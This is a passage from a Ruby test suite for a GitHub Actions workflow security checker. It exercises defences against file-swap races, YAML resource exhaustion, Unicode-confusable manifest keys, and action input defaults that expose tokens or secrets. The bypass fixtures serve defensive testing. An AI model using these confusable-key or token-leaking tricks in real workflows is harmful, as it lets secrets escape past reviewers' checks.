  def test_rejects_workflow_symlink_swap_between_lstat_and_descriptor_open
    Dir.mktmpdir("workflow-security-file-open-race") do |root|
      victim = File.join(root, ".github/workflows/victim.yml")
      safe = File.join(root, "safe.yml")
      write_yaml(root, "safe.yml", base_workflow)
      write_yaml(root, ".github/workflows/victim.yml", EVIL_WORKFLOW)

      errors, triggered = check_with_trace(root, :open_relative) do |event|
        next false unless event.binding.local_variable_get(:label) == ".github/workflows/victim.yml"

        File.rename(victim, File.join(root, "original.yml"))
        File.symlink(safe, victim)
        true
      end

      assert triggered
      assert_error errors, ".github/workflows/victim.yml is a symlink"
    end
  end

  def test_rejects_symlink_swap_after_read_when_opened_inode_is_unchanged
    Dir.mktmpdir("workflow-security-file-read-race") do |root|
      victim = File.join(root, ".github/workflows/victim.yml")
      safe = File.join(root, "safe.yml")
      write_yaml(root, "safe.yml", base_workflow)
      write_yaml(root, ".github/workflows/victim.yml", EVIL_WORKFLOW)

      errors, triggered = check_with_trace(root, :read_yaml_file) do |event|
        next false unless event.binding.local_variable_get(:path) == Pathname(victim)

        File.rename(victim, File.join(root, "original.yml"))
        File.symlink(safe, victim)
        keep_open_descriptor_fingerprint_stable(event)
        true
      end

      assert triggered
      assert_error errors, ".github/workflows/victim.yml is a symlink"
      assert_error errors, ".github/workflows/victim.yml changed while it was read"
    end
  end

  def test_rejects_file_swap_after_read_when_opened_inode_is_unchanged
    Dir.mktmpdir("workflow-security-file-swap") do |root|
      victim = File.join(root, ".github/workflows/victim.yml")
      safe = File.join(root, "safe.yml")
      write_yaml(root, "safe.yml", base_workflow)
      write_yaml(root, ".github/workflows/victim.yml", EVIL_WORKFLOW)

      errors, triggered = check_with_trace(root, :read_yaml_file) do |event|
        next false unless event.binding.local_variable_get(:path) == Pathname(victim)

        File.rename(victim, File.join(root, "original.yml"))
        File.rename(safe, victim)
        keep_open_descriptor_fingerprint_stable(event)
        true
      end

      assert triggered
      assert_error errors, ".github/workflows/victim.yml changed while it was read"
    end
  end

  def test_rejects_in_place_changes_during_file_read
    Dir.mktmpdir("workflow-security-file-change") do |root|
      victim = File.join(root, ".github/workflows/victim.yml")
      write_yaml(root, ".github/workflows/victim.yml", EVIL_WORKFLOW)

      errors, triggered = check_with_trace(root, :read_yaml_file) do |event|
        next false unless event.binding.local_variable_get(:path) == Pathname(victim)

        File.binwrite(victim, base_workflow)
        true
      end

      assert triggered
      assert_error errors, ".github/workflows/victim.yml changed while it was read"
    end
  end

  def test_walks_pinned_directory_when_workflows_is_replaced
    Dir.mktmpdir("workflow-security-directory-swap") do |root|
      workflows = File.join(root, ".github/workflows")
      replacement = File.join(root, "replacement-workflows")
      write_yaml(root, ".github/workflows/evil.yml", EVIL_WORKFLOW)
      write_yaml(root, "replacement-workflows/safe.yml", base_workflow)

      errors, triggered = check_with_trace(root, :walk_directory) do |event|
        next false unless event.binding.local_variable_get(:directory) == Pathname(workflows)

        File.rename(workflows, File.join(root, "original-workflows"))
        File.rename(replacement, workflows)
        true
      end

      assert triggered
      assert_error errors, ".github/workflows/evil.yml changed or disappeared during scan"
      assert_error errors, ".github/workflows changed or was replaced during scan"
    end
  end

  def test_rejects_file_type_change_between_classification_and_open
    Dir.mktmpdir("workflow-security-type-race") do |root|
      victim = File.join(root, ".github/workflows/victim.yml")
      write_yaml(root, ".github/workflows/victim.yml", EVIL_WORKFLOW)

      errors, triggered = check_with_trace(root, :open_relative) do |event|
        next false unless event.binding.local_variable_get(:label) == ".github/workflows/victim.yml"

        File.rename(victim, File.join(root, "original.yml"))
        Dir.mkdir(victim)
        true
      end

      assert triggered
      assert_error errors, ".github/workflows/victim.yml changed or was replaced while it was opened"
    end
  end

  def test_rejects_workflow_disappearance_after_discovery
    Dir.mktmpdir("workflow-security-disappearance") do |root|
      victim = File.join(root, ".github/workflows/victim.yml")
      write_yaml(root, ".github/workflows/victim.yml", EVIL_WORKFLOW)

      errors, triggered = check_with_trace(root, :parse) do |event|
        next false unless event.binding.local_variable_get(:path) == Pathname(victim)

        File.unlink(victim)
        true
      end

      assert triggered
      assert_error errors, ".github/workflows/victim.yml uses pull_request_target"
      assert_error errors, ".github/workflows/victim.yml changed or disappeared during scan"
    end
  end

  def test_directory_permission_errors_fail_closed
    Dir.mktmpdir("workflow-security-directory-permissions") do |root|
      locked_directory = File.join(root, ".github", "locked")
      write_yaml(root, ".github/workflows/safe.yml", base_workflow)
      write_yaml(root, ".github/locked/config.yml", "uses: actions/checkout@v4\n")
      File.chmod(0, locked_directory)

      assert_raises(Errno::EACCES) { WorkflowSecurityChecker.new(root).check }
    ensure
      File.chmod(0o700, locked_directory) if File.exist?(locked_directory)
    end
  end

  def test_file_permission_errors_fail_closed
    Dir.mktmpdir("workflow-security-file-permissions") do |root|
      locked_file = File.join(root, ".github/workflows/locked.yml")
      write_yaml(root, ".github/workflows/locked.yml", base_workflow)
      File.chmod(0, locked_file)

      assert_raises(Errno::EACCES) { WorkflowSecurityChecker.new(root).check }
    ensure
      File.chmod(0o600, locked_file) if File.exist?(locked_file)
    end
  end

  def test_accepts_an_ordinary_workflow_within_resource_limits
    assert_empty check(base_workflow)
  end

  def test_enforces_source_size_just_below_and_above_the_limit
    below = pad_source(base_workflow, WorkflowSecurityChecker::MAX_SOURCE_BYTES - 1)
    above = pad_source(base_workflow, WorkflowSecurityChecker::MAX_SOURCE_BYTES + 1)

    assert_empty check(below)
    assert_error check(above), "exceeds YAML source limit"
  end

  def test_enforces_scalar_size_just_below_and_above_the_limit
    below = workflow_with_scalar(WorkflowSecurityChecker::MAX_SCALAR_BYTES - 1)
    above = workflow_with_scalar(WorkflowSecurityChecker::MAX_SCALAR_BYTES + 1)

    assert_empty check(below)
    assert_error check(above), "scalar exceeds"
  end

  def test_enforces_node_count_just_below_and_above_the_limit
    below = workflow_with_node_count(WorkflowSecurityChecker::MAX_AST_NODES - 1)
    above = workflow_with_node_count(WorkflowSecurityChecker::MAX_AST_NODES + 1)

    assert_empty check(below)
    assert_error check(above), "AST exceeds"
  end

  def test_enforces_nesting_just_below_and_above_the_limit
    below = workflow_with_nesting(WorkflowSecurityChecker::MAX_NESTING - 1)
    above = workflow_with_nesting(WorkflowSecurityChecker::MAX_NESTING + 1)

    assert_empty check(below)
    assert_error check(above), "nesting exceeds"
  end

  def test_rejects_5000_nested_flow_mappings_without_exhausting_the_ruby_stack
    nested = "{ next: " * 4_999 + "{}" + " }" * 4_999

    assert_error check("#{base_workflow}nested: #{nested}\n"), "nesting exceeds"
  end

  def test_rejects_an_eight_mib_scalar_before_parsing
    scalar = "x" * (8 * 1024 * 1024)

    assert_error check("#{base_workflow}large: #{scalar}\n"), "exceeds YAML source limit"
  end

  def test_aggregate_budget_accepts_exact_boundaries_and_rejects_one_over
    counters = WorkflowResourceBudget::DEFAULT_LIMITS.keys - %i[traversal_depth recursive_depth wall_seconds]
    counters.each do |name|
      budget = WorkflowResourceBudget.new(name => 2)
      2.times { budget.consume(name) }

      error = assert_raises(WorkflowResourceBudget::Exceeded, name.to_s) { budget.consume(name) }
      assert_includes error.message, WorkflowResourceBudget::LABELS.fetch(name)
    end

    %i[traversal_depth recursive_depth].each do |name|
      budget = WorkflowResourceBudget.new(name => 2)
      budget.observe(name, 2)

      error = assert_raises(WorkflowResourceBudget::Exceeded, name.to_s) { budget.observe(name, 3) }
      assert_includes error.message, WorkflowResourceBudget::LABELS.fetch(name)
    end
  end

  def test_procfs_empty_children_nil_counts_only_the_root_process
    read_lengths = []
    reader = Object.new
    reader.define_singleton_method(:read) do |length|
      read_lengths << length
      nil
    end

    File.stub(:directory?, true) do
      File.stub(:open, proc { |_path, _mode, &block| block.call(reader) }) do
        assert_equal 1, BoundedGitCommand.send(:linux_descendant_count, 123)
      end
    end
    assert_equal [4_097], read_lengths
  end

  def test_procfs_children_metadata_remains_bounded_and_strictly_parsed
    File.stub(:directory?, true) do
      File.stub(:open, proc { |_path, _mode, &block| block.call(StringIO.new("1" * 4_097)) }) do
        error = assert_raises(RuntimeError) { BoundedGitCommand.send(:linux_descendant_count, 123) }
        assert_equal "Git process tree metadata is too large", error.message
      end
      File.stub(:open, proc { |_path, _mode, &block| block.call(StringIO.new("not-a-pid")) }) do
        assert_raises(ArgumentError) { BoundedGitCommand.send(:linux_descendant_count, 123) }
      end
    end
  end

  def test_linux_procfs_empty_children_metadata_is_accepted
    skip "Linux procfs regression" unless RUBY_PLATFORM.include?("linux")

    assert_equal 1, BoundedGitCommand.send(:linux_descendant_count, Process.pid)
  end

  def test_many_tiny_hardlinked_files_count_every_path_alias
    Dir.mktmpdir("workflow-security-hardlinks") do |root|
      original = File.join(root, ".github/workflows/000.yml")
      write_yaml(root, ".github/workflows/000.yml", base_workflow)
      3.times { |index| File.link(original, File.join(root, ".github/workflows/#{index + 1}.yml")) }

      exact = WorkflowSecurityChecker.new(root, budget: WorkflowResourceBudget.new(yaml_files: 4)).check
      assert_empty exact

      File.link(original, File.join(root, ".github/workflows/4.yml"))
      over = WorkflowSecurityChecker.new(root, budget: WorkflowResourceBudget.new(yaml_files: 4)).check
      assert_equal ["resource budget exceeded: checked YAML file count (limit 4)"], over
    end
  end

  def test_few_large_files_enforce_cumulative_candidate_bytes_at_the_boundary
    Dir.mktmpdir("workflow-security-cumulative-bytes") do |root|
      write_yaml(root, ".github/workflows/a.yml", pad_source(base_workflow, 6_000))
      write_yaml(root, ".github/workflows/b.yml", pad_source(base_workflow, 6_000))

      exact = WorkflowSecurityChecker.new(root, budget: WorkflowResourceBudget.new(candidate_bytes: 12_000)).check
      assert_empty exact

      write_yaml(root, ".github/workflows/b.yml", pad_source(base_workflow, 6_001))
      over = WorkflowSecurityChecker.new(root, budget: WorkflowResourceBudget.new(candidate_bytes: 12_000)).check
      assert_equal ["resource budget exceeded: candidate YAML bytes (limit 12000)"], over
    end
  end

  def test_parser_aggregate_counters_do_not_reset_between_files
    Dir.mktmpdir("workflow-security-parser-aggregates") do |root|
      write_yaml(root, ".github/workflows/a.yml", base_workflow)
      write_yaml(root, ".github/workflows/b.yml", base_workflow)
      nodes = ast_node_count(base_workflow) * 2
      scalars = scalar_byte_count(base_workflow) * 2

      exact = WorkflowSecurityChecker.new(
        root,
        budget: WorkflowResourceBudget.new(ast_nodes: nodes, scalar_bytes: scalars, yaml_documents: 2)
      ).check
      assert_empty exact

      node_error = WorkflowSecurityChecker.new(root, budget: WorkflowResourceBudget.new(ast_nodes: nodes - 1)).check
      assert_equal ["resource budget exceeded: aggregate YAML AST nodes (limit #{nodes - 1})"], node_error

      scalar_error = WorkflowSecurityChecker.new(root, budget: WorkflowResourceBudget.new(scalar_bytes: scalars - 1)).check
      assert_equal ["resource budget exceeded: aggregate YAML scalar bytes (limit #{scalars - 1})"], scalar_error

      document_error = WorkflowSecurityChecker.new(root, budget: WorkflowResourceBudget.new(yaml_documents: 1)).check
      assert_equal ["resource budget exceeded: YAML document count (limit 1)"], document_error
    end
  end

  def test_deep_directory_tree_enforces_depth_before_reading_yaml
    Dir.mktmpdir("workflow-security-depth") do |root|
      write_yaml(root, ".github/workflows/safe.yml", base_workflow)
      FileUtils.mkdir_p(File.join(root, ".github/a/b/c"))
      exact = WorkflowSecurityChecker.new(root, budget: WorkflowResourceBudget.new(traversal_depth: 3)).check
      assert_empty exact

      FileUtils.mkdir_p(File.join(root, ".github/a/b/c/d"))
      over = WorkflowSecurityChecker.new(root, budget: WorkflowResourceBudget.new(traversal_depth: 3)).check
      assert_equal ["resource budget exceeded: directory traversal depth (limit 3)"], over
    end
  end

  def test_repeated_local_action_references_are_counted_before_deduplication
    workflow = <<~YAML
      name: repeated local actions
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
    YAML
    reference = "          - uses: $/actions/fixture\n"

    assert_empty check(workflow + (reference * WorkflowSecurityChecker::MAX_LOCAL_ACTION_REFERENCES))
    assert_equal(
      ["resource budget exceeded: local-action reference count (limit 128)"],
      check(workflow + (reference * (WorkflowSecurityChecker::MAX_LOCAL_ACTION_REFERENCES + 1)))
    )
  end

  def test_alias_bomb_and_many_errors_stop_with_one_fail_closed_error
    aliases = (["*anchor"] * (WorkflowSecurityChecker::MAX_YAML_ALIASES + 1)).join(", ")
    alias_errors = check("#{base_workflow}anchor: &anchor value\naliases: [#{aliases}]\n")
    assert_equal ["resource budget exceeded: YAML alias count (limit 64)"], alias_errors

    steps = (WorkflowSecurityChecker::MAX_ERRORS + 1).times.map do |index|
      "          - uses: owner/action#{index}@mutable\n"
    end.join
    errors = check(<<~YAML + steps)
      name: many errors
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
    YAML
    assert_equal ["resource budget exceeded: reported error count (limit 128)"], errors
  end

  def test_129_file_64_mib_probe_is_rejected_before_any_source_read
    Dir.mktmpdir("workflow-security-aggregate-probe") do |root|
      directory = File.join(root, ".github/workflows")
      FileUtils.mkdir_p(directory)
      small, extra = 67_108_928.divmod(129)
      129.times do |index|
        path = File.join(directory, format("%03d.yml", index))
        File.binwrite(path, base_workflow)
        File.truncate(path, small + (index < extra ? 1 : 0))
      end

      reads = 0
      trace = TracePoint.new(:call) do |event|
        reads += 1 if event.defined_class == WorkflowSecurityChecker && event.method_id == :read_yaml_file
      end
      allocated_before = GC.stat.fetch(:total_allocated_objects)
      started = Process.clock_gettime(Process::CLOCK_MONOTONIC)
      errors = trace.enable { WorkflowSecurityChecker.new(root).check }
      elapsed = Process.clock_gettime(Process::CLOCK_MONOTONIC) - started
      allocated = GC.stat.fetch(:total_allocated_objects) - allocated_before

      assert_equal ["resource budget exceeded: candidate YAML bytes (limit 16777216)"], errors
      assert_equal 0, reads
      assert_operator elapsed, :<, 2.0
      assert_operator allocated, :<, 50_000
    ensure
      trace&.disable
    end
  end

  def test_cancellation_and_wall_clock_timeout_fail_closed
    Dir.mktmpdir("workflow-security-cancel") do |root|
      write_yaml(root, ".github/workflows/safe.yml", base_workflow)
      cancelled = WorkflowResourceBudget.new
      cancelled.cancel!
      assert_equal(
        ["resource budget exceeded: cancellation (limit 0)"],
        WorkflowSecurityChecker.new(root, budget: cancelled).check
      )
    end

    with_git_repository do |root|
      budget = WorkflowResourceBudget.new(wall_seconds: 0.01)
      trace = TracePoint.new(:call) do |event|
        next unless event.defined_class == RepositoryWorkflowSecurityChecker && event.method_id == :run_git

        trace.disable { sleep 0.02 }
      end
      errors = trace.enable { RepositoryWorkflowSecurityChecker.new(root, budget: budget).check }
      assert_equal ["resource budget exceeded: wall-clock seconds (limit 0.01)"], errors
    ensure
      trace&.disable
    end
  end

  def test_repository_check_accepts_a_clean_committed_checkout
    with_git_repository do |root|
      assert_empty RepositoryWorkflowSecurityChecker.new(root).check
    end
  end

  def test_repository_check_accepts_a_committed_self_repository_action
    with_git_repository(workflow: workflow_with_local_action) do |root|
      write_yaml(root, "actions/fixture/action.yml", node_action("main: index.js", "pre: scripts/pre.js", "post: scripts/post.js"))
      write_yaml(root, "actions/fixture/index.js", "console.log('fixture')\n")
      write_yaml(root, "actions/fixture/scripts/pre.js", "console.log('pre')\n")
      write_yaml(root, "actions/fixture/scripts/post.js", "console.log('post')\n")
      git_commit(root)

      assert_empty RepositoryWorkflowSecurityChecker.new(
        root,
        local_action_policies: TEST_LOCAL_ACTION_POLICIES
      ).check
    end
  end

  def test_repository_check_accepts_only_policy_values_for_local_node_action_inputs_and_defaults
    workflow = workflow_with_secure_local_action([
      ["mode", "safe"],
      ["revision", '"${{ github.sha }}"'],
      ["OPTIONAL", '""'],
      ["FLAG", '"false"'],
      [nil, nil]
    ])
    with_git_repository(workflow: workflow) do |root|
      write_secure_action(root, mode_default: "safe")
      git_commit(root)

      assert_empty RepositoryWorkflowSecurityChecker.new(
        root,
        local_action_policies: TEST_LOCAL_ACTION_POLICIES
      ).check
    end
  end

  def test_repository_check_rejects_mixed_case_token_default_when_with_is_omitted
    workflow = workflow_with_secure_local_action([[nil, nil]])
    with_git_repository(workflow: workflow) do |root|
      write_yaml(root, "actions/secure/action.yml", <<~YAML)
        name: bypass fixture
        description: fixture
        inputs:
          mode:
            Default: "${{ github.token }}"
          revision:
            default: pinned
          optional:
            required: true
          flag:
            default: "false"
        runs:
          using: node20
          main: index.js
      YAML
      write_yaml(root, "actions/secure/index.js", "console.log('bypass fixture')\n")
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(
        root,
        local_action_policies: TEST_LOCAL_ACTION_POLICIES
      ).check

      assert_error errors, 'input default "mode" uses unapproved expression "${{ github.token }}"'
    end
  end

  def test_repository_check_accepts_canonical_local_action_input_names_and_literal_defaults
    workflow = workflow_with_secure_local_action([
      ["MODE", "safe"],
      ["Optional", '""'],
      [nil, nil]
    ])
    with_git_repository(workflow: workflow) do |root|
      write_yaml(root, "actions/secure/action.yml", <<~YAML)
        name: canonical fixture
        description: fixture
        inputs:
          MODE:
            Description: mode
            Default: safe
          Revision:
            DEFAULT: pinned
          OPTIONAL:
            Required: true
          Flag:
            default: "false"
        runs:
          using: node20
          main: index.js
      YAML
      write_yaml(root, "actions/secure/index.js", "console.log('canonical fixture')\n")
      git_commit(root)

      assert_empty RepositoryWorkflowSecurityChecker.new(
        root,
        local_action_policies: TEST_LOCAL_ACTION_POLICIES
      ).check
    end
  end

  def test_repository_check_rejects_runner_incompatible_action_root_properties
    root_keys = [
      "Inputs",
      "input\u017f",
      "inpu\u212As",
      "\u0130nputs",
      "\u0131nputs",
      "i\u0307nputs",
      "\uFF49\uFF4E\uFF50\uFF55\uFF54\uFF53"
    ]

    root_keys.each do |root_key|
      with_git_repository(workflow: workflow_with_local_action) do |root|
        write_yaml(root, "actions/fixture/action.yml", <<~YAML)
          name: confusable fixture
          description: fixture
          #{root_key}:
            mode:
              default: safe
          runs:
            using: node20
            main: index.js
        YAML
        write_yaml(root, "actions/fixture/index.js", "console.log('fixture')\n")
        git_commit(root)

        errors = RepositoryWorkflowSecurityChecker.new(
          root,
          local_action_policies: { "actions/fixture" => LOCAL_NO_INPUTS }
        ).check
        assert_error errors, "action manifest root property"
      end
    end
  end

  def test_repository_check_rejects_exact_long_s_omitted_input_reproduction
    policy = local_action_policy("mode" => local_input_policy(literal_values: ["safe"]))
    with_git_repository(workflow: workflow_with_local_action("actions/secure")) do |root|
      write_yaml(root, "actions/secure/action.yml", <<~YAML)
        name: long s reproduction
        description: fixture
        inputſ:
          mode:
            default: safe
        runs:
          using: node20
          main: index.js
      YAML
      write_yaml(root, "actions/secure/index.js", "console.log('fixture')\n")
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(
        root,
        local_action_policies: { "actions/secure" => policy }
      ).check

      assert_error errors, "action manifest root property name \"inputſ\" must be ASCII"
      assert_error errors, "policy permits inputs absent from its manifest"
    end
  end

  def test_repository_check_applies_exact_root_policy_to_nested_local_actions
    child_policy = local_action_policy("mode" => local_input_policy(literal_values: ["safe"]))
    with_git_repository(workflow: workflow_with_local_action("actions/parent")) do |root|
      write_yaml(root, "actions/parent/action.yml", composite_action("actions/child"))
      write_yaml(root, "actions/child/action.yml", <<~YAML)
        name: nested long s
        description: fixture
        inputſ:
          mode:
            default: safe
        runs:
          using: node20
          main: index.js
      YAML
      write_yaml(root, "actions/child/index.js", "console.log('fixture')\n")
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(
        root,
        local_action_policies: {
          "actions/parent" => LOCAL_NO_INPUTS,
          "actions/child" => child_policy
        }
      ).check

      assert_error errors, "actions/child/action.yml:3 action manifest root property name \"inputſ\" must be ASCII"
      assert_error errors, "local action $/actions/child policy permits inputs absent from its manifest"
    end
  end

  def test_repository_check_rejects_ambiguous_input_roots_and_yaml_forms
    policy = local_action_policy("mode" => local_input_policy(literal_values: ["safe"]))
    manifests = {
      'duplicate mapping key "inputs"' => <<~YAML,
        name: duplicate root
        inputs: { mode: { default: safe } }
        inputs: { mode: { default: safe } }
        runs: { using: node20, main: index.js }
      YAML
      "must be ASCII" => <<~YAML,
        name: folded roots
        inputs: { mode: { default: safe } }
        inputſ: { mode: { default: unsafe } }
        runs: { using: node20, main: index.js }
      YAML
      "YAML aliases are not supported" => <<~YAML,
        name: alias root
        inputs: &inputs { mode: { default: safe } }
        copy: *inputs
        runs: { using: node20, main: index.js }
      YAML
      "YAML merge keys are not supported" => <<~YAML,
        name: merged root
        base: &base { inputs: { mode: { default: safe } } }
        <<: *base
        runs: { using: node20, main: index.js }
      YAML
      "explicit YAML tags are not supported" => <<~YAML,
        name: tagged root
        inputs: !<tag:example.invalid,2026:inputs> { mode: { default: safe } }
        runs: { using: node20, main: index.js }
      YAML
      "mapping keys must be scalars" => <<~YAML
        name: object root
        ? [inputs]
        : { mode: { default: safe } }
        runs: { using: node20, main: index.js }
      YAML
    }

    manifests.each do |expected, manifest|
      with_git_repository(workflow: workflow_with_local_action("actions/secure")) do |root|
        write_yaml(root, "actions/secure/action.yml", manifest)
        write_yaml(root, "actions/secure/index.js", "console.log('fixture')\n")
        git_commit(root)

        errors = RepositoryWorkflowSecurityChecker.new(
          root,
          local_action_policies: { "actions/secure" => policy }
        ).check
        assert_error errors, expected
      end
    end
  end

  def test_repository_check_rejects_invalid_utf8_action_manifest_root
    with_git_repository(workflow: workflow_with_local_action) do |root|
      path = File.join(root, "actions/fixture/action.yml")
      FileUtils.mkdir_p(File.dirname(path))
      File.binwrite(path, "name: invalid UTF-8\ninput\xFFs: {}\nruns: { using: node20, main: index.js }\n".b)
      write_yaml(root, "actions/fixture/index.js", "console.log('fixture')\n")
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(
        root,
        local_action_policies: { "actions/fixture" => LOCAL_NO_INPUTS }
      ).check
      assert errors.any? { |error| error.include?("not valid YAML") || error.include?("parsed unambiguously") }, errors.join("\n")
    end
  end

  def test_repository_check_resolves_omitted_required_input_to_empty_string
    policy = local_action_policy(
      "mode" => local_input_policy(literal_values: ["safe"])
    )
    with_git_repository(workflow: workflow_with_local_action("actions/secure")) do |root|
      write_yaml(root, "actions/secure/action.yml", <<~YAML)
        name: required fixture
        description: fixture
        inputs:
          mode:
            required: true
        runs:
          using: node20
          main: index.js
      YAML
      write_yaml(root, "actions/secure/index.js", "console.log('required fixture')\n")
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(
        root,
        local_action_policies: { "actions/secure" => policy }
      ).check

      assert_error errors, 'omitted input "mode" resolves to unapproved value ""'
    end
  end

  def test_repository_check_rejects_nonliteral_local_action_defaults_even_when_policy_allows_expression
    expressions = [
      "${{ github.token }}",
      "${{ secrets.DEPLOY_KEY }}",
      "${{ env.DEPLOY_KEY }}",
      "${{ vars.DEPLOY_KEY }}",
      "${{ needs.build.outputs.token }}",
      "${{ matrix.token }}",
      "${{ steps.auth.outputs.token }}",
      "${{ runner.temp }}",
      "${{ inputs.mode }}",
      "${{ format('{0}', github.token) }}",
      "${{ join(github.event.issue.labels.*.name, ',') }}",
      "prefix-${{ github.token }}"
    ]

    expressions.each do |expression|
      policy = local_action_policy(
        "mode" => local_input_policy(expression_values: [expression])
      )
      with_git_repository(workflow: workflow_with_local_action("actions/secure")) do |root|
        write_yaml(root, "actions/secure/action.yml", <<~YAML)
          name: expression fixture
          description: fixture
          inputs:
            mode:
              default: #{expression.dump}
          runs:
            using: node20
            main: index.js
        YAML
        write_yaml(root, "actions/secure/index.js", "console.log('expression fixture')\n")
        git_commit(root)

        errors = RepositoryWorkflowSecurityChecker.new(
          root,
          local_action_policies: { "actions/secure" => policy }
        ).check
        assert_error errors, "input default \"mode\" uses unapproved expression #{expression.inspect}"
      end
    end
  end

  def test_repository_check_rejects_ambiguous_or_wrong_type_local_action_input_metadata
    cases = [
      ["must be a string scalar", "default: false\n"],
      ["must be a string scalar", "default: null\n"],
      ["case-insensitive duplicate metadata key \"Default\"", "default: safe\nDefault: safe\n"],
      ["case-insensitive duplicate metadata key \"REQUIRED\"", "required: true\nREQUIRED: false\ndefault: safe\n"],
      ["case-insensitive duplicate metadata key \"DESCRIPTION\"", "description: first\nDESCRIPTION: second\ndefault: safe\n"],
      ["metadata key \"defaulſ\" must be ASCII", "defaulſ: safe\n"]
    ]

    cases.each do |expected, metadata|
      policy = local_action_policy("mode" => local_input_policy(literal_values: ["safe"]))
      fields = metadata.lines.map { |line| "    #{line}" }.join
      manifest = <<~YAML + fields + <<~YAML
        name: metadata fixture
        description: fixture
        inputs:
          mode:
      YAML
        runs:
          using: node20
          main: index.js
      YAML
      with_git_repository(workflow: workflow_with_local_action("actions/secure")) do |root|
        write_yaml(root, "actions/secure/action.yml", manifest)
        write_yaml(root, "actions/secure/index.js", "console.log('metadata fixture')\n")
        git_commit(root)

        errors = RepositoryWorkflowSecurityChecker.new(
          root,
          local_action_policies: { "actions/secure" => policy }
        ).check
        assert_error errors, expected
      end
    end
  end

  def test_repository_check_rejects_case_insensitive_duplicate_manifest_and_caller_inputs
    policy = local_action_policy("mode" => local_input_policy(literal_values: ["safe"]))
    workflow = <<~YAML
      name: duplicate caller input
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: $/actions/secure
              with:
                mode: safe
                MODE: safe
    YAML
    with_git_repository(workflow: workflow) do |root|
      write_yaml(root, "actions/secure/action.yml", <<~YAML)
        name: duplicate manifest input
        description: fixture
        inputs:
          mode:
            default: safe
          Mode:
            default: safe
        runs:
          using: node20
          main: index.js
      YAML
      write_yaml(root, "actions/secure/index.js", "console.log('duplicate fixture')\n")
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(
        root,
        local_action_policies: { "actions/secure" => policy }
      ).check
      assert_error errors, 'with contains case-insensitive duplicate input "MODE"'
      assert_error errors, 'manifest contains case-insensitive duplicate input "Mode"'
    end
  end

  def test_repository_check_rejects_nonstring_caller_inputs_and_aliased_or_merged_defaults
    null_workflow = workflow_with_secure_local_action([["mode", "null"]])
    with_git_repository(workflow: null_workflow) do |root|
      write_secure_action(root, mode_default: "safe")
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(
        root,
        local_action_policies: TEST_LOCAL_ACTION_POLICIES
      ).check
      assert_error errors, 'input "mode" must be a string scalar'
    end

    boolean_workflow = workflow_with_secure_local_action([["flag", "false"]])
    with_git_repository(workflow: boolean_workflow) do |root|
      write_secure_action(root, mode_default: "safe")
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(
        root,
        local_action_policies: TEST_LOCAL_ACTION_POLICIES
      ).check
      assert_error errors, 'input "flag" must be a string scalar'
    end

    manifests = [
      <<~YAML,
        name: alias fixture
        description: fixture
        inputs:
          mode:
            default: &safe safe
            copy: *safe
        runs: { using: node20, main: index.js }
      YAML
      <<~YAML
        name: merge fixture
        description: fixture
        fields: &fields
          default: safe
        inputs:
          mode:
            <<: *fields
        runs: { using: node20, main: index.js }
      YAML
    ]
    manifests.each do |manifest|
      policy = local_action_policy("mode" => local_input_policy(literal_values: ["safe"]))
      with_git_repository(workflow: workflow_with_local_action("actions/secure")) do |root|
        write_yaml(root, "actions/secure/action.yml", manifest)
        write_yaml(root, "actions/secure/index.js", "console.log('ambiguous fixture')\n")
        git_commit(root)

        errors = RepositoryWorkflowSecurityChecker.new(
          root,
          local_action_policies: { "actions/secure" => policy }
        ).check
        assert(errors.any? { |error| error.include?("YAML aliases are not supported") || error.include?("YAML merge keys are not supported") }, errors.join("\n"))
      end
    end
  end

  def test_repository_check_accepts_composite_input_forwarding_to_nested_local_action
    parent_policy = local_action_policy("mode" => local_input_policy(literal_values: ["safe"]))
    child_policy = local_action_policy(
      "mode" => local_input_policy(expression_values: ["${{ inputs.mode }}"])
    )
    with_git_repository(workflow: workflow_with_local_action("actions/parent")) do |root|
      write_yaml(root, "actions/parent/action.yml", <<~YAML)
        name: parent
        description: fixture
        inputs:
          Mode:
            Default: safe
        runs:
          using: composite
          steps:
            - uses: $/actions/child
              with:
                MODE: "${{ inputs.mode }}"
      YAML
      write_yaml(root, "actions/child/action.yml", <<~YAML)
        name: child
        description: fixture
        inputs:
          mode:
            required: true
        runs:
          using: node20
          main: index.js
      YAML
      write_yaml(root, "actions/child/index.js", "console.log('child fixture')\n")
      git_commit(root)

      assert_empty RepositoryWorkflowSecurityChecker.new(
        root,
        local_action_policies: {
          "actions/parent" => parent_policy,
          "actions/child" => child_policy
        }
      ).check
    end
  end

  def test_repository_check_reports_cycles_without_skipping_nested_input_defaults
    input_policy = local_action_policy("mode" => local_input_policy(literal_values: ["safe"]))
    policies = {
      "actions/a" => input_policy,
      "actions/b" => LOCAL_NO_INPUTS
    }
    workflow = <<~YAML
      name: cyclic omissions
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: $/actions/a
              with:
                mode: safe
    YAML
    with_git_repository(workflow: workflow) do |root|
      write_yaml(root, "actions/a/action.yml", <<~YAML)
        name: a
        description: fixture
        inputs:
          mode:
            required: true
        runs:
          using: composite
          steps:
            - uses: $/actions/b
      YAML
      write_yaml(root, "actions/b/action.yml", composite_action("actions/a"))
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(
        root,
        local_action_policies: policies
      ).check
      assert_error(
        errors,
        "local composite action dependency cycle detected: $/actions/a -> $/actions/b -> $/actions/a"
      )
      assert_error errors, 'actions/b/action.yml:6 local action $/actions/a omitted input "mode" resolves to unapproved value ""'
    end
  end

  def test_repository_check_rejects_case_insensitive_duplicate_policy_inputs
    duplicate_policy = local_action_policy(
      "mode" => local_input_policy(literal_values: ["safe"]),
      "MODE" => local_input_policy(literal_values: ["safe"])
    )
    with_git_repository(workflow: workflow_with_local_action("actions/secure")) do |root|
